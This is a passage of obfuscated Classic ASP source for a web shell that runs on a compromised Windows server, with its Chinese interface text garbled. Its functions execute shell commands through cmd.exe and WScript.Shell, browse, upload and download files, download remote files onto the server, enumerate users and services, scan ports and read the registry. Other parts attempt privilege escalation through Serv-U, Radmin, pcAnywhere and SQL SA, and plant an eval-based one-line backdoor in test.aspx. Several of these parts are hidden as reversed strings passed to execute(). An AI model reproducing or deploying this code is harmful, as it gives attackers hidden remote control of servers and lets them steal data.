dt<>'retnec'=ngila rt<>rt/<>dt/<>b/<Ϣűɼ>B< >tnof/<8>sgnidbew=ecaf tnof<>s=di '2'=napsloc dt<>'elddim'=ngilav 'retnec'=ngila rt<>'005'=htdiw elbat<>''=noitca 'tsop'=dohtem '1mrof'=eman mrof<>rb<>retnec<j"))
End Function



Function MainMenu()
j"<script language=javascript>function MM_show(s){if (document.getElementById(s).style.display==""""){document.getElementById(s).style.display=""none"";}else{document.getElementById(s).style.display="""";}}</script><table width='100%' cellspacing='0' cellpadding='0'><tr><td height='5'></td></tr><tr><td><center><font color=pink><font size=1.0>"&mName&"</font></font></center><hr color=#424242 size=1 ></td></tr>":If ObT(0,1)=" " Then
j"<tr><td height='24'>Ȩ</td></tr>"
Else
j"<tr><td onClick=""MM_show('menud')""><input onMouseOver=""this.style.cursor='hand'"" type=button value='Disk & Files'></td></tr><tr><td height=4></td></tr><tr><td valign=""top"" align=center><table border=0  id=menud style=""display='none'"">"
Set ABC=New LBF:j ABC.ShowDriver():Set ABC=Nothing

j"</table></td></tr><tr><td valign=""top"" align=center><table border=0><tr><td id=d width=95 onMouseOver=""this.style.backgroundColor='#696969'"" onMouseOut=""this.style.backgroundColor='#121212'""><a href='javascript:ShowFolder("""&RePath(WWWRoot)&""")'><font face='wingdings'>8</font> վĿ¼"&ef
j cdx&"<a href='javascript:ShowFolder("""&RePath(RootPath)&""")'>"&cxd&" Ŀ"&ef
j cdx&"<a href='?Action=goback' target='FileFrame'>"&cxd&" ϼĿ¼"&ef
j cdx&"<a href='javascript:FullForm("""&RePath(Session("FolderPath")&"\Newfile")&""",""NewFolder"")'>"&cxd&" ½--Ŀ"&ef
j cdx&"<a href='?Action=EditFile' target='FileFrame'>"&cxd&" ½--ı"&ef
j cdx&"<a href='?Action=UpFile' target='FileFrame'>"&cxd&" ϴ--ļ"&ef
j cdx&"<a href='?Action=Cmd1Shell' target='FileFrame'>"&cxd&" ִ---CMD"&ef
j cdx&"<a href='?Action=cmdx' target='FileFrame'>"&cxd&" ִ--CMD2"&ef
j cdx&"<a href='?Action=ScanDriveForm' target='FileFrame'>"&cxd&" --Ȩ"&ef
j cdx&"<a href='?Action=php' target='FileFrame'>"&cxd&" ű--̽"&ef
j cdx&"<a href='?Action=PageAddToMdb' target='FileFrame'>"&cxd&" "&ef
j cdx&"<a href='?Action=upload' target='FileFrame'>"&cxd&" --ļ"&ef&"</table><hr></td></tr>"
End If
j"</tr><tr><td height=4></td></tr><tr><td onClick=""MM_show('menuc')""><input onMouseOver=""this.style.cursor='hand1'"" type=button value='Information'></td></tr><tr><td height=4></td></tr><tr><td valign=""top"" align=center><table border=0  id=menuc style=""display='none'"">"
j cdx&"<a href='?Action=Course' target='FileFrame'>"&cxd&" û__˺"&ef
j cdx&"<a href='?Action=getTerminalInfo' target='FileFrame'>"&cxd&" ˿__"&ef
j cdx&"<a href='?Action=Alexa' target='FileFrame'>"&cxd&" __֧"&ef
j cdx&"<a href='?Action=Servu' target='FileFrame'>"&cxd&" Servu-Ȩ"&ef
j cdx&"<a href='?Action=suftp' target='FileFrame'>"&cxd&" Su---FTP"&ef
j cdx&"<a href='?Action=MMD' target='FileFrame'>"&cxd&" SQL-----SA"&ef
j cdx&"<a href='http://odayexp.com/h4cker/sql/' target='FileFrame'>"&cxd&" SQL---"&ef
j cdx&"<a href='?Action=radmin' target='FileFrame'>"&cxd&" RadminȨ"&ef
j cdx&"<a href='?Action=pcanywhere4' target='FileFrame'>"&cxd&" Pcanywhere"&ef
j cdx&"<a href='?Action=ScanPort' target='FileFrame'>"&cxd&" ˿ɨ"&ef
j cdx&"<a href='?Action=ReadREG' target='FileFrame'>"&cxd&" ȡע"&ef
j cdx&"<a href='?Action=TSearch' target='FileFrame'>"&cxd&" __ļ"&ef&"</tr></table>"
j"<hr><tr><td><input onMouseOver=""this.style.cursor='hand'"" type=button value='   Special     '></td</tr><tr><td height=4></td></tr><tr><td align=center><table border=0>"
j cdx&"<a href='?Action=EditPower&PowerPath=\\.\"&OOOO&"' target='FileFrame'>"&cxd&" <font color=red>ɱɱɱɱɱ"&ef
j cdx&"<a href='?Action=hiddenshell' target='FileFrame'>"&cxd&" <font color=red>Ӹ</font>"&ef
j cdx&"<a href='http://www.odayexp.com/h4cker/tuoku/' target='FileFrame'>"&cxd&" <font color=red>ջ</font>"&ef
j cdx&"<a href='javascript:FullForm("""&RePath(Session("FolderPath")&"\vti_cnf..\\")&""",""NewFolder"")'>"&cxd&"  <font color=red>Ŀ¼</font>"&ef
j cdx&"<a href='?Action=ProFile' target='FileFrame'>"&cxd&" <font color=red>ļ--"&ef
j"<hr><tr><td><input onMouseOver=""this.style.cursor='hand'"" type=button value=' ѯ '></td</tr><tr><td height=4></td></tr><tr><td align=center><table border=0>"
j cdx&"<a href='http://www.aizhan.com/siteall/"&str1&"' target='FileFrame'>"&cxd&" ۺϲѯ"&ef
j cdx&"<a href='http://www.114best.com/ip/114.aspx?w="&str1&"' target='FileFrame'>"&cxd&" ͬѯ"&ef
j cdx&"<a href='http://mytool.chinaz.com/baidusort.aspx?host="&str1&"&sortType=0' target='FileFrame'>"&cxd&" Ȩزѯ"&ef
j cdx&"<a href='http://tool.chinaz.com/Tools/Robot.aspx?url="&str1&"&btn=++ѯ+' target='blank'>"&cxd&" <font color=red>Ůѯ"&ef
j cdx&"<a href='?Action=Logout' target='_top'>"&cxd&" <font color=green>˳--½</a></td></tr></hr></table>"
end function
function Cmdx()
execute(shisanfun(")>retnec/<>aeratxet/<(j: lladaer.tuodts.))dmc(tseuqer&c/ &)xdmc(tseuqer(cexe.nhltpircSo j: fi dne lladaer.tuodts.))dmc(tseuqer&c/ exe.dmc(cexe.nhltpircSo jneht exe.dmc=)xdmc(tseuqer fi:txeN emuseR rorrE nO:) >72=swor 051=sloc ylnodaer aeratxet<(j:) >mrof/<>'tibmuS'=eulav timbus=epyt tupni<(j:) >rb<>06=ezis 'dmc'=eman txet=epyt tupni<(j:) >rb<>'exe.dmc'=eulav 06=ezis 'xdmc'=eman txet=epyt tupni<(j:) >'tsop'=dohtem mrof<>retnec<(j"))
end function



Function Course()
SI="<br><table width='80%' align='center'><tr><td height='20' colspan='3' align='center' id=s><b>ϵͳû</b></td></tr>"
on error resume next
for each obj in getObject("WinNT://.")
err.clear
if OBJ.StartType="" then
SI=SI&"<tr><td height=""20"" id=d>&nbsp;"&obj.Name&"</td><td id=d>&nbsp;ϵͳû()</td></tr><tr>" 
end if
if OBJ.StartType=2 then lx="Զ"
if OBJ.StartType=3 then lx="ֶ"
if OBJ.StartType=4 then lx=""
if LCase(mid(obj.path,4,3))<>"win" and OBJ.StartType=2 then
SI1=SI1&"<tr><td height=""20"" id=d>&nbsp;"&obj.Name&"</td><td height=""20"" id=d>&nbsp;"&obj.DisplayName&"<tr><td height=""20"" id=d colspan=""2"">[:"&lx&"]<font>&nbsp;"&obj.path&"</font></td></tr>"
else
SI2=SI2&"<tr><td height=""20"" id=d>&nbsp;"&obj.Name&"</td><td height=""20"" id=d>&nbsp;"&obj.DisplayName&"<tr><td height=""20"" bgcolor=""#FFFFFF"" colspan=""2"">[:"&lx&"]<font color=#3399FF>&nbsp;"&obj.path&"</font></td></tr>"
end if
next
j SI&SI0&SI1&SI2&"</table>"
End Function
respnose.Write strBAD&Action
Function IIf(var, val1, val2)
If var=True Then
IIf=val1
Else
IIf=val2
End If
End Function
Function GetTheSizes(num)
Dim i, arySize(4)
arySize(0)="B"
arySize(1)="KB"
arySize(2)="MB"
arySize(3)="GB"
arySize(4)="TB"
While(num / 1024 >= 1)
num=Fix(num / 1024 * 100) / 100
i=i + 1
WEnd
GetTheSizes=num&" "&arySize(i)
End Function
Function HtmlEncodes(str)
If IsNull(str) Then Exit Function
HtmlEncodes=Server.HTMLEncode(str)
End Function

function downfile(path)
execute(shisanfun("gnihton = mso tesesolc.msohsulf.esnopserdaer.mso etirwyranib.esnopsermaerts-tetco/noitacilppa = epyttnetnoc.esnopser8-ftu = tesrahc.esnopserezis.mso ,htgnel-tnetnoc redaehdda.esnopser)zs,htap(dim & =emanelif ;tnemhcatta ,noitisopsid-tnetnoc redaehdda.esnopser1+)\,htap(verrtsni=zshtap elifmorfdaol.mso1 = epyt.msonepo.mso))0,6(tbo(tcejboetaerc = mso tesraelc.esnopser"))
end function
function htmlencode(s)
  if not isnull(s) then
    s = replace(s, ">", ">")
    s = replace(s, "<", "<")
    s = replace(s, chr(39), "'")
    s = replace(s, chr(34), """")
    s = replace(s, chr(20), " ")
    htmlencode = s
  end if
end function
execute(shisanfun("noitcnuF dnE>elbat/<>mrof/<>rt/<>dt/<>''=eulav 'timbuS'=eman 'timbus'=epyt tupni< >'52'=ezis  'elif'=epyt 'eliFlacoL'=eman tupni<>'04'=ezis '&)exe.dmC\&)htaPredloF(noisseS(htaPeRR&'=eulav 'htaPoT'=eman tupni<·>dt<>rt<>'atad-mrof/trapitlum'=epytcne 'tsoP=2noitcA&eliFpU=noitcA?&LRU&'=noitca 'tsop'=dohtem 'mroFpU'=eman mrof<>'retnec'=ngila '0'=gnicapsllec '0'=gniddapllec '0'=redrob elbat<>rb<>rb<>rb<j  fI dnE  dnE.esnopseR )(rrEwohS &lruypoc& j IS j lrUkcaB&IS=IS gnihton=U teSgnihton=F teSfI dnE fi dnE  >retnec/<ɩ&崫&ϩ&emaNU&>rb<>rb<>rb<>retnec<=IS nehT 0=rebmun.rrE fI emaNU sAevaS.F eslE  txen emuser rorre no!ϩ&ĸһ&ѡ·&ȫĩ&崫&>rb<=IS  neht 0=eziSeliF.F rO =emaNU fI )htaPoT(mrof.U=emaNU)eliFlacoL(AU.U=F teS CPU wen=U teSnehT tsoP=)2noitcA(tseuqeR fI )(eliFpU noitcnuF"))
function cmd1shell()
execute(shisanfun("is j>mrof/<>aeratxet/<&)31(rhc&is=isfi dnefi dneaaa&is=is)eurt ,elifpmetzs(elifeteled.osf llacesolc.xclelifo)lladaer.xclelifo(edocnelmth.revres=aaa)0 ,eslaf ,1 ,elifpmetzs( eliftxetnepo.sf = xclelifo tes)tcejbometsyselif.gnitpircs(tcejboetaerc = sf tes)eurt ,0 ,elifpmetzs &  >  & dmcfed &  c/ &htapllehs( nur.sw llac)txt.dmc(htappam.revres = elifpmetzs)tcejbometsyselif.gnitpircs(tcejboetaerc.revres=osf tes)llehs.tpircsw(tcejboetaerc.revres=sw tes)llehs.tpircsw(tcejboetaerc.revres=sw testxen emuser rorre noesleaaa&is=islladaer.tuodts.dd=aaa)dmcfed& c/ &htapllehs(cexe.mc=dd tes))0,1(tbo(tcejboetaerc=mc tesneht sey=)tpircsw(mrof.tseuqer fineht ><)dmc(mrof.tseuqer fi>'dmc'=ssalc ';044:thgieh;%001:htdiw'=elyts aeratxet<>'ִ'=eulav 'timbus'=epyt tupni< >'&dmcfed&'=eulav '%29:htdiw'=elyts 'dmc'=eman tupni<llehs.tpircsw>&dekcehc&'sey'=eulav 'tpircsw'=eman 'xobkcehc'=epyt c=ssalc tupni<>'%07:htdiw'=elyts '&htapllehs&'=eulav 'ps'=eman tupni<·llehs>'tsop'=dohtem mrof<=is)dmc(tseuqer = dmcfed neht ><)dmc(tseuqer fi=dekcehc neht sey><)tpircsw(tseuqer fiexe.dmc = htapllehs neht =htapllehs fi)htapllehs(noisses=htapllehs)ps(tseuqer = )htapllehs(noisses neht ><)ps(tseuqer fidekcehc =dekcehc"))
end function
Function upload()
j"<br><table width='80%' bgcolor='menu' border='0' cellspacing='1' cellpadding='0' align='center'>" 
j"ʱرմ˹"
j" ص:޻...Ϊ˽ʡ.޻<hr/>"
j"<form method=post>"
j"<select onChange='this.form.theUrl.value=this.value;'>"
j"<option value=''>ó</option>"
j"<input name=theUrl value='http://' size=80><input type=submit value='  '><br/>"
j"<input name=thePath value='" & HtmlEncode(Server.MapPath(".")) & "\' size=80>"
j"<input type=checkbox name=overWrite value=2>ڸǡ"
j"<input type=hidden value=downFromUrl name=theAct>"
j"</form>"
j"<hr/>"
If isDebugMode = False Then
On Error Resume Next
End If:Dim Http, theUrl, thePath, stream, fileName, overWrite
theUrl = Request("theUrl")
thePath = Request("thePath")
overWrite = Request("overWrite")
Set stream = Server.CreateObject("ad"&e&"odb.st"&e&"ream")
Set Http = Server.CreateObject("MSXML2.XMLHTTP")
If overWrite <> 2 Then:overWrite = 1:End If
Http.Open "GET", theUrl, False
Http.Send()
If Http.ReadyState <> 4 Then 
End If
With stream
.Type = 1
.Mode = 3
.Open
.Write Http.ResponseBody
.Position = 0
.SaveToFile thePath, overWrite
If Err.Number = 3004 Then
Err.Clear
fileName = Split(theUrl, "/")(UBound(Split(theUrl, "/")))
If fileName = "" Then
fileName = "index.htm.txt"
End If
thePath = thePath & "\" & fileName
.SaveToFile thePath, overWrite
j"error,ΪļѴڣع̺͵ַг ִ  ļ Ϊֽڣ"
End If
.Close
End With
chkErr(Err)
Set Http = Nothing
Set Stream = Nothing
If isDebugMode = False Then
On Error Resume Next
End If
If Request("ice")="fso" Then
response.Redirect str1&"test.aspx"
elseif Request("ice")="fsos" then
response.Redirect str1&"test.php"
elseif Request("ice")="jztxt" then
response.Redirect "http://"&serveru&"/global.asa"
elseif Request("ice")="killdoor" then
response.Redirect str1&"killdoor.asp"
end if
End Function:Function TSearch():dim st:st=timer():RW="<br><table width='600' bgcolor='' border='0' cellspacing='1' cellpadding='0' align='center'><form method='post'>"
  RW=RW & "<tr><td height='20' align='center' bgcolor=''></td></tr>"
  RW=RW & "<tr><td bgcolor=''>&nbsp;·&nbsp;&nbsp;<input name='SFpath' value='" & WWWRoot & "' style='width:390'>&nbsp;ע:·ʹ"","".</td></tr>"
  RW=RW & "<tr><td bgcolor=''>&nbsp;ļ<input name='Sfk' style='width:200'>&nbsp;<input type='submit' value='' class='submit'>&nbsp;[Ҳ]</td></tr>"  
  RW=RW & "</form></table>"
  j RW : RW=""
  if Request.Form("Sfk")<>"" then
  Set newsearch=new SearchFile
  newsearch.Folders=trim(Request.Form("SFpath"))
  newsearch.keyword=trim(Request.Form("Sfk"))
  newsearch.Search
  Set newsearch=Nothing
  j"Mr"&(timer()-st)*1000&"<hr>"
  end if
End Function 

Class SearchFile
 dim Folders,keyword,objFso,Counter
 Private Sub Class_Initialize
  Set objFso=Server.CreateObject(ObT(0,0))
  Counter=0
 End Sub
 Private Sub Class_Terminate
    Set objFso=Nothing
 End Sub
 Function Search
  Folders=split(Folders,",")
  flag=instr(keyword,"\") or instr(keyword,"/")
  flag=flag or instr(keyword,":")
  flag=flag or instr(keyword,"|")
  flag=flag or instr(keyword,"&")
  if flag then
    j"<table align='center' width='600'><hr><p align='center'><font color='red'>PIֲܰ/\:|&</font><br>"
 Exit Function
  else
    j"<table align='center' width='600'><hr>"
  end if
  dim i
  for i=0 to ubound(Folders)
    Call GetAllFile(Folders(i))
  next
  j"<p align='center'><font color='red'>"&Counter&"</font>Y<br>"
 End Function
 Private Function GetAllFile(Folder)
  dim objFd,objFs,objFf
  Set objFd=objFso.GetFolder(Folder)
  Set objFs=objFd.SubFolders
  Set objFf=objFd.Files
  dim strFdName
  On Error Resume Next
  For Each OneDir In objFs
    strFdName=OneDir.Name
    If strFdName<>"Config.Msi" EQV strFdName<>"RECYCLED" EQV strFdName<>"RECYCLER" EQV strFdName<>"System Volume Information" Then 
      SFN=Folder&"\"&strFdName
      Call GetAllFile(SFN)
 End If
  Next
  dim strFlName
  For Each OneFile In objFf
    strFlName=OneFile.Name
    If strFlName<>"desktop.ini" EQV strFlName<>"folder.htt" Then
      FN=Folder&"\"&strFlName
   Counter=Counter+ColorOn(FN)
 End If
  Next
  Set objFd=Nothing
  Set objFs=Nothing
  Set objFf=Nothing
 End Function
 Private Function CreatePattern(keyword)   
   CreatePattern=keyword
   CreatePattern=Replace(CreatePattern,".","\.")
   CreatePattern=Replace(CreatePattern,"+","\+")
   CreatePattern=Replace(CreatePattern,"(","\(")
   CreatePattern=Replace(CreatePattern,")","\)")
   CreatePattern=Replace(CreatePattern,"[","\[")
   CreatePattern=Replace(CreatePattern,"]","\]")
   CreatePattern=Replace(CreatePattern,"{","\{")
   CreatePattern=Replace(CreatePattern,"}","\}")
   CreatePattern=Replace(CreatePattern,"*","[^\\\/]*")
   CreatePattern=Replace(CreatePattern,"?","[^\\\/]{1}")
   CreatePattern="("&CreatePattern&")+"
 End Function
 Private Function ColorOn(FileName)
   dim objReg
   Set objReg=new RegExp
   objReg.Pattern=CreatePattern(keyword)
   objReg.IgnoreCase=True
   objReg.Global=True
   retVal=objReg.Test(Mid(FileName,InstrRev(FileName,"\")+1))
   if retVal then
     OutPut=objReg.Replace(Mid(FileName,InstrRev(FileName,"\")+1),"<font color=''>$1</font>")
     OutPut="<table align='center' width='600'>&nbsp;" & Mid(FileName,1,InstrRev(FileName,"\")) & OutPut
  j OutPut
  Response.flush
  ColorOn=1
   else
     ColorOn=0
   end if
   Set objReg=Nothing
 End Function
End Class


execute(shisanfun("noitcnuf dnE:fI dnE:)'¼Ŀվڲ'(trela=kcilcno ###=lrUnepo:eslE:knalb_=tegrat &lrUeht&/=lrUnepo:fI dnE:)2 ,lrUeht(diM = lrUeht:nehT / = )1 ,lrUeht(tfeL fI:)/ ,\ ,lrUeht(ecalpeR = lrUeht:)1 + )htaPeht(neL ,htaPesu(diM = lrUeht:nehT )htaPeht(esaCL = )))htaPeht(neL ,htaPesu(tfeL(esaCL fI:)/(htaPpaM.revreS = htaPeht:htaPeht ,lrUeht miD:)htaPesu(lrUnepo noitcnuf:noitcnuF dnE:fi dne:B & eziSeht = eziSehTteg: nehT 4201< eziSeht dnA 0 => eziSeht fI:fi dne:K & 001 / )001 * )4201 / eziSeht((xiF = eziSehTteg: nehT )4201 * 4201( < eziSeht dnA 4201 => eziSeht fI:fi dne:M & 001 / )001 * ))4201 * 4201( / eziSeht((xiF = eziSehTteg: nehT )4201 * 4201 * 4201( < eziSeht dnA )4201 * 4201( => eziSeht fI:fi dne:G & 001 / )001 * ))4201 * 4201 * 4201( / eziSeht((xiF = eziSehTteg: nehT )4201 * 4201 * 4201( => eziSeht fI:)eziSeht(eziSehTteg noitcnuF:noitcnuF dnE:fi dne:>'&htaPrewoP&=htaPrewoP&2=epyTevaS&rewoPevaS=noitcA?'=ferh.noitacol=kcilcno =eulav nottub=epyt tupni< >tnof/<δ>26FF26#=roloc tnof< = setubirttAteg:esle:>'&htaPrewoP&=htaPrewoP&1=epyTevaS&rewoPevaS=noitcA?'=ferh.noitacol=kcilcno =eulav nottub=epyt tupni< >tnof/<>der=roloc tnof< = setubirttAteg: neht 0=KOtidE fi:)\\,\,htaPrewoP(ecalper=htaPrewoP:fI dnE:0=KOtidE:1 - eulaVtni = eulaVtni:nehT 1 => eulaVtni fI:fI dnE:0=KOtidE:2 - eulaVtni = eulaVtni:nehT 2 => eulaVtni fI:fI dnE:0=KOtidE:4 - eulaVtni = eulaVtni:nehT 4 => eulaVtni fI:fI dnE:8 - eulaVtni = eulaVtni:nehT 8 => eulaVtni fI:fI dnE:61 - eulaVtni = eulaVtni:nehT 61 => eulaVtni fI:fI dnE:23 - eulaVtni = eulaVtni:nehT 23 => eulaVtni fI:fI dnE:46 - eulaVtni = eulaVtni:nehT 46 => eulaVtni fI:fI dnE:821 - eulaVtni = eulaVtni:nehT 821 => eulaVtni fI:1=KOtidE:KOtidE miD:)htaPrewoP,eulaVtni(setubirttAteg noitcnuF:noitcnuF dnE:eltiTrts = eltiTyMteg:)htaPrewoP,setubirttA.enOeht(setubirttAteg &  :̬״Ȩǰ>rb< & eltiTrts = eltiTrts:desseccAtsaLetaD.enOeht &  :ʷú>rb< & eltiTrts = eltiTrts:deifidoMtsaLetaD.enOeht &  :޺>rb< & eltiTrts = eltiTrts: detaerCetaD.enOeht &  :ʱ>rb< & eltiTrts = eltiTrts: )eziS.enOeht(eziSehTteg &  :С>rb< & eltiTrts = eltiTrts:  & htaP.enOeht &  :·>rb< & eltiTrts = eltiTrts:eltiTrts miD:)htaPrewoP,enOeht(eltiTyMteg noitcnuF:bus dne:gnihtoN = eliFeht teS:)htaPrewoP,eliFeht(eltiTyMteg j:)htaPrewoP(eliFteG.Xosf = eliFeht teS:),,htaPrewoP(ecalper=htaPrewoP:)htaPrewoP(rewoPtidE bus:bus dne:gnihtoN = eliFeht teS:fi dne:>tpircs/<;)(esolc.wodniw;)(daoler.noitacol.renepo.wodniw;)'ɶ'(trela>'tpircsavaj'=egaugnal tpircs< j:7=setubirttA.eliFeht:esle:>tpircs/<;)(esolc.wodniw;)(daoler.noitacol.renepo.wodniw;)'⹦Ѽ'(trela>'tpircsavaj'=egaugnal tpircs< j:23=setubirttA.eliFeht:neht 1=epyTevaS fi:)htaPrewoP(eliFteG.Xosf = eliFeht teS:)epyTevaS,htaPrewoP(rewoPevaS bus"))

Function ScReWr(folder)
execute(shisanfun("rtSrWeR = rWeRcSgnihtoN = OSF teSgnihtoN = redloFtseT teSgnihtoN = tsiLeliFtseT teSfi dnEfi dnEeurT,emaneliFdnR & redlof eliFeteleD.OSF >naps/<д>';xp11:ezis-tnof'=elyts naps< & rtSrWeR = rtSrWeReslE >tnof/<x>wolley=roloc '1'=ezis 'sgnidbew'=ecaf tnof<>naps/<д>';xp11:ezis-tnof'=elyts naps< & rtSrWeR = rtSrWeRraelC.rrenehT rre fIeurT,emaneliFdnR & redlof eliFtxeTetaerC.OSF >naps/<>';xp11:ezis-tnof'=elyts naps< = rtSrWeReslEfI dnEeurT,emaneliFdnR & redlof eliFeteleD.OSF >naps/<д>';xp11:ezis-tnof'=elyts naps< & rtSrWeR = rtSrWeReslE >tnof/<x>wolley=roloc '1'=ezis 'sgnidbew'=ecaf tnof<>naps/<д>';xp11:ezis-tnof'=elyts naps< & rtSrWeR = rtSrWeRraelC.rrenehT rre fIeurT,emaneliFdnR & redlof eliFtxeTetaerC.OSF >tnof/<x>wolley=roloc '1'=ezis 'sgnidbew'=ecaf tnof<>naps/<>';xp11:ezis-tnof'=elyts naps< = rtSrWeRraelC.rrenehT rre fItxeNtsiLeliFtseT ni A hcaE roFpmt. & )won(dnoceS & )won(etuniM & )won(ruoH & )won(yaD & pmet\ = emaneliFdnRsredloFbuS.redloFtseT = tsiLeliFtseT teS)redlof(redloFteG.OSF = redloFtseT teS)tcejbOmetsySeliF.gnitpircS(tcejboetaerC.revreS = OSF teSemaneliFdnR,rtSrWeR,tsiLeliFtseT,redloFtseT,OSF miD txen emuser rorre no"))
End Function

function php()
execute(shisanfun(">rb<>mrof/<>sosf=eci&lrUmorFnwod=tcAeht&2=etirWrevo&php.tset\&htaptoor&=htaPeht&&tphp&=lrUeht&daolpu=noitcA?=noitca tsop=dohtem 2mrof=eman mrof<j>rb<>mrof/<>osf=eci&lrUmorFnwod=tcAeht&2=etirWrevo&xpsa.tset\&htaptoor&=htaPeht&&txpsa&=lrUeht&daolpu=noitcA?=noitca tsop=dohtem 2mrof=eman mrof<j>retnec<>'02'=thgieh dt<>rt<>retnec/<>a/<>tnof/<>b/<)!Բɾ(>b<>der=roloc 5=ezis tnof<>'ledjpa=noitcA?'=ferh a<>p<>tnof/<>retnec<>rb<>p<>rb<>rb<>p<>rb<>p<>rb<>rb<>retnec/< ;psbn&;psbn&;psbn&>emarfi/<>001=thgieh 003=htdiw xpsa.tset=crs emarfi< ;psbn&;psbn&;psbn&;psbn&>emarfi/<>001=thgieh 003=htdiw psj.tset=crs emarfi< ;psbn&;psbn&;psbn&;psbn&>emarfi/<>001=thgieh 003=htdiw php.tset=crs emarfi<>retnec<joo_oo tseT xpsa&)26(rhc&&)73(rhc&;))efasnu,]w[metI.tseuqeR(lave(etirW.esnopseR&)73(rhc&&)06(rhc&&)26(rhc&&)73(rhc& eslaf=tseuqeRetadilav tpircsJ=egaugnaL egaP @%&)06(rhc&etirW.))xpsa.tset(htappam.revres(eliFtxeTetaerC.osfoo_oo tseT psJetirW.))psj.tset(htappam.revres(eliFtxeTetaerC.osf>?)(ofniphp php?<>?'oo_oo' ohce PHP?<etirW.))php.tset(htappam.revres(eliFtxeTetaerC.osf))0,0(tBo(tcejbOetaerC.revreS=osf testxeN emuseR rorrE nO"))
End function

On Error Resume Next
function apjdel():set fso=Server.CreateObject("Scripting.FileSystemObject"):fso.DeleteFile(server.mappath("test.aspx")):fso.DeleteFile(server.mappath("test.php")):fso.DeleteFile(server.mappath("test.jsp")):j"ɾ!":End function

Dim T1
Class UPC
  Dim D1,D2
  Public Function Form(F)
F=lcase(F)
If D1.exists(F) then:Form=D1(F):else:Form="":end if
  End Function

  Public Function UA(F)
F=lcase(F)
If D2.exists(F) then:set UA=D2(F):else:set UA=new FIF:end if
  End Function
  Private Sub Class_Initialize
  Dim TDa,TSt,vbCrlf,TIn,DIEnd,T2,TLen,TFL,SFV,FStart,FEnd,DStart,DEnd,UpName
set D1=CreateObject(ObT(4,0))
if Request.TotalBytes<1 then Exit Sub
set T1 = CreateObject(ObT(6,0))
T1.Type = 1 : T1.Mode =3 : T1.Open
T1.Write  Request.BinaryRead(Request.TotalBytes)
T1.Position=0 : TDa =T1.Read : DStart = 1
DEnd = LenB(TDa)
set D2=CreateObject(ObT(4,0))
vbCrlf = chrB(13) & chrB(10)
set T2 = CreateObject(ObT(6,0))
TSt = MidB(TDa,1, InStrB(DStart,TDa,vbCrlf)-1)
TLen = LenB (TSt)
DStart=DStart+TLen+1
while (DStart + 10) < DEnd
  DIEnd = InStrB(DStart,TDa,vbCrlf & vbCrlf)+3
  T2.Type = 1 : T2.Mode =3 : T2.Open
  T1.Position = DStart
  T1.CopyTo T2,DIEnd-DStart
  T2.Position = 0 : T2.Type = 2 : T2.Charset ="gb2312"
  TIn = T2.ReadText : T2.Close
  DStart = InStrB(DIEnd,TDa,TSt)
  FStart = InStr(22,TIn,"name=""",1)+6
  FEnd = InStr(FStart,TIn,"""",1)
  UpName = lcase(Mid (TIn,FStart,FEnd-FStart))
  if InStr (45,TIn,"filename=""",1) > 0 then
set TFL=new FIF
FStart = InStr(FEnd,TIn,"filename=""",1)+10
FEnd = InStr(FStart,TIn,"""",1)
FStart = InStr(FEnd,TIn,"Content-Type: ",1)+14
FEnd = InStr(FStart,TIn,vbCr)
TFL.FileStart =DIEnd
TFL.FileSize = DStart -DIEnd -3
if not D2.Exists(UpName) then
  D2.add UpName,TFL
end if
  else
T2.Type =1 : T2.Mode =3 : T2.Open
T1.Position = DIEnd : T1.CopyTo T2,DStart-DIEnd-3
T2.Position = 0 : T2.Type = 2
T2.Charset ="gb2312"
SFV = T2.ReadText
T2.Close
if D1.Exists(UpName) then
  D1(UpName)=D1(UpName)&", "&SFV
else
  D1.Add UpName,SFV
end if
  end if
  DStart=DStart+TLen+1
wend
TDa=""
set T2 =nothing
  End Sub
  Private Sub Class_Terminate
if Request.TotalBytes>0 then
  D1.RemoveAll:D2.RemoveAll
  set D1=nothing:set D2=nothing
  T1.Close:set T1 =nothing
end if
  End Sub
End Class

Class FIF
dim FileSize,FileStart
  Private Sub Class_Initialize
  FileSize = 0
  FileStart= 0
  End Sub
  Public function SaveAs(F)
  dim T3
  SaveAs=true
  if trim(F)="" or FileStart=0 then exit function
  set T3=CreateObject(ObT(6,0))
 T3.Mode=3 : T3.Type=1 : T3.Open
 T1.position=FileStart
 T1.copyto T3,FileSize
 T3.SaveToFile F,2
 T3.Close
 set T3=nothing
 SaveAs=false
end function
End Class
Class LBF
  Dim CF
  Private Sub Class_Initialize
SET CF=CreateObject(ObT(0,0))
  End Sub
  Private Sub Class_Terminate
Set CF=Nothing
  End Sub
Function ShowDriver()
For Each D in CF.Drives
  j cdx&"<a href='javascript:ShowFolder("""&D.DriveLetter&":\\"")'>&nbspش ("&D.DriveLetter&":)</a><br></td></tr>" 
Next
  End Function
Function IsIco(ia,ib,ta)
	If ShowFileIco=true Then
      IsIco = " <img src='"&IcoPath&ia&"'> "
	  If ib<>"" Then
	  IsIco = "<img src='"&IcoPath&ib&"'> "
	  End If
	Else
	  IsIco = "&nbsp;<font face='wingdings' color='#dddddd' size='6'>"&ta&"</font>  "
	End If
End Function
Function FileIco(FName)
  If ShowFileIco=true Then
    TypeList =  ".asp.asa.bat.bmp.com.doc.db.dll.exe.gif.htm.html.inc.ini.jpg.js.log.mdb.mid.mp3.png.php.rm.rar.swf.txt.wav.xls.xml.zip.jsp.aspx.;"
    FileType = lcase(Mid(FName, InstrRev(FName,".")+1))
    If Instr(TypeList,"."&FileType)>0 then
      Ico = FileType&".gif"
    Else
      Ico = "default.gif"
    End If

    FileIco = "<img src='"&IcoPath&Ico&"' border='0'> "
  Else 
    FileIco="<font face='wingdings' color='#dddddd' size='3'>2</font> "
  End If
End Function
Function Show1File(Path) 
Set FOLD=CF.GetFolder(Path)
i=0
SI="<table width='100%' border='0' cellspacing='0' cellpadding='6'><tr>" 
For Each F in FOLD.subfolders
SI=SI&"<td height=10 width=17% align=center><div style='border:1px solid #383838;padding-bottom:4px'>"
SI=SI&IsIco("","folder.gif","0")
si=si&"<a href='javascript:ShowFolder("""&RePath(Path&"\"&F.Name)&""")' title=""""><br>"&F.Name&"</a><br><a href='javascript:FullForm("""&RePath(Path&"\"&F.Name)&""",""CopyFolder"")'  onclick='return yesok()' class='am' title=''>Copy</a> <a href='javascript:FullForm("""&Replace(Path&"\"&F.Name,"\","\\")&""",""DelFolder"")' onclick='return yesok()' class='am' title='ɾ'>Del</a> <a href='javascript:FullForm("""&RePath(Path&"\"&F.Name)&""",""MoveFolder"")' onclick='return yesok()' class='am' title='ƶ'>Move</a> </div></td>"
i=i+1
If i mod 6=0 then SI=SI&"</tr><tr>"
Next
SI=SI&"</tr><tr><td height=2></td></tr></table>"
j SI &"" : SI="":i=0
